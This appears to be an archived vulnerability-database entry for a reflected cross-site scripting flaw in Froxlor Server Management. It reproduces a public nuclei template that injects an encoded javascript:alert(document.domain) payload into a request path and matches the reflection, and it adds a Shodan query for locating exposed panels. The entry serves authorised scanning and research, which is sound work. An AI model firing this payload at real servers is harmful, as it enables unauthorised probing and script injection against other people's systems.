---
title: 'froxlor-xss: Froxlor Server Management - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: froxlor
product: Froxlor Server Management
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/froxlor-xss.yaml
biupoc_url: https://poc.biu.life/ti/RmFFlKj1R7iOs8guyHdi_saOWDee1Mq8B4jXHd2KRt5acdM5k5G5EqA3iaKAFjfUPiZH7SI_48uUqIIKMprCM1YYEBEftxsqjv4z2bg38Kc
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-34070
- https://security.snyk.io/vuln/SNYK-PHP-FROXLORFROXLOR-6836785
- https://github.com/advisories/GHSA-x525-54hf-xr53
- https://www.vulncheck.com/advisories/froxlor-froxlor-server-management-panel-persistent-cross-site-scripting
- https://www.exploit-db.com/exploits/49063
- https://nvd.nist.gov/vuln/detail/CVE-2020-36978
- https://www.sentinelone.com/vulnerability-database/cve-2024-34070/
- https://github.com/froxlor/Froxlor/security/advisories/GHSA-x525-54hf-xr53
- https://avd.aquasec.com/nvd/2024/cve-2024-34070/
- https://db.gcve.eu/vuln/ghsa-x525-54hf-xr53
---

# froxlor-xss: Froxlor Server Management - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RmFFlKj1R7iOs8guyHdi_saOWDee1Mq8B4jXHd2KRt5acdM5k5G5EqA3iaKAFjfUPiZH7SI_48uUqIIKMprCM1YYEBEftxsqjv4z2bg38Kc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Froxlor Server Management
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Froxlor Server Management is susceptible to cross-site scripting via clicking the forgot password link. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: froxlor-xss

info:
  name: Froxlor Server Management - Cross-Site Scripting
  author: tess
  severity: medium
  description: |
    Froxlor Server Management is susceptible to cross-site scripting via clicking the forgot password link. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-79
    cpe: cpe:2.3:a:froxlor:froxlor:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Froxlor Server Management Panel"
    product: froxlor
    vendor: froxlor
  tags: froxlor,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php/javascript%26colon%3Balert(document.domain);dd%26sol%3b%26sol%3b'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "javascript&colon;alert(document.domain);dd&sol;&sol;"
          - "Froxlor"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c67d729e80b8c5d9767ed1982f341321db03d324132a7c6c63dc2cf3ee1d18cb02210094f86f4e13190f4888095b1912b82ec2899dba984a9fef45060ec0f51b38181a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_froxlor-xss-froxlor-server-management-cross-site-scripting.yaml`](../../pocs/2025/2025_froxlor-xss-froxlor-server-management-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/froxlor-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-34070
- https://security.snyk.io/vuln/SNYK-PHP-FROXLORFROXLOR-6836785
- https://github.com/advisories/GHSA-x525-54hf-xr53
- https://www.vulncheck.com/advisories/froxlor-froxlor-server-management-panel-persistent-cross-site-scripting
- https://www.exploit-db.com/exploits/49063
- https://nvd.nist.gov/vuln/detail/CVE-2020-36978
- https://www.sentinelone.com/vulnerability-database/cve-2024-34070/
- https://github.com/froxlor/Froxlor/security/advisories/GHSA-x525-54hf-xr53
- https://avd.aquasec.com/nvd/2024/cve-2024-34070/
- https://db.gcve.eu/vuln/ghsa-x525-54hf-xr53
